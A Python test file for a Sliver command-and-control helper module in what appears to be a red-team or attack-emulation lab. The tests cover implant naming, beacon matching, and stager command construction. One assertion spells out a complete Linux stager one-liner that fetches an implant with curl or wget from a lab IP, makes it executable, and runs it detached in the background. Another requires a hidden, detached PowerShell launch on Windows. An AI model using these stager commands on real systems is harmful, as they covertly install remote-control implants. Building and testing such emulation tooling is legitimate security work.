from types import SimpleNamespace

from attacks.sliver.sliver_c2 import implant_name
from attacks.sliver.sliver_c2 import build_stager_cmd
from attacks.sliver.sliver_c2 import pick_beacon


def test_implant_name_is_deterministic_and_safe():
    n = implant_name("http", "linux", "10.10.40.20", "abc123")
    assert n == "slv_http_linux_10_10_40_20_abc123"
    assert n == implant_name("http", "linux", "10.10.40.20", "abc123")  # stable given run_id


def test_implant_name_differs_per_run():
    assert implant_name("http", "linux", "10.10.40.20", "r1") != \
           implant_name("http", "linux", "10.10.40.20", "r2")


def test_build_stager_cmd_linux_detaches_and_falls_back():
    c = build_stager_cmd("linux", "http://10.10.20.20:8080/slv", "slv")
    assert c == ("( curl -fsS http://10.10.20.20:8080/slv -o /tmp/slv || "
                 "wget -qO /tmp/slv http://10.10.20.20:8080/slv ) && "
                 "chmod +x /tmp/slv && setsid nohup /tmp/slv >/dev/null 2>&1 < /dev/null &")


def test_build_stager_cmd_windows_is_hidden_and_detached():
    c = build_stager_cmd("windows", "http://10.10.20.20:8080/slv.exe", "slv.exe")
    assert "powershell" in c.lower()
    assert "-WindowStyle Hidden" in c
    assert "Start-Process" in c  # detached run
    assert "slv.exe" in c


def _b(name, t):
    return SimpleNamespace(name=name, first_contact=t)


def test_pick_beacon_matches_this_run():
    items = [_b("slv_http_linux_10_10_40_20_r2", 100.0)]
    assert pick_beacon(items, "slv_http_linux_10_10_40_20_r2", 50.0) is items[0]


def test_pick_beacon_rejects_stale_same_name():
    # identical name but checked in BEFORE this run started -> not ours
    stale = [_b("slv_http_linux_10_10_40_20_r2", 10.0)]
    assert pick_beacon(stale, "slv_http_linux_10_10_40_20_r2", 50.0) is None


def test_pick_beacon_no_match_returns_none():
    assert pick_beacon([_b("other", 100.0)], "slv_x", 50.0) is None
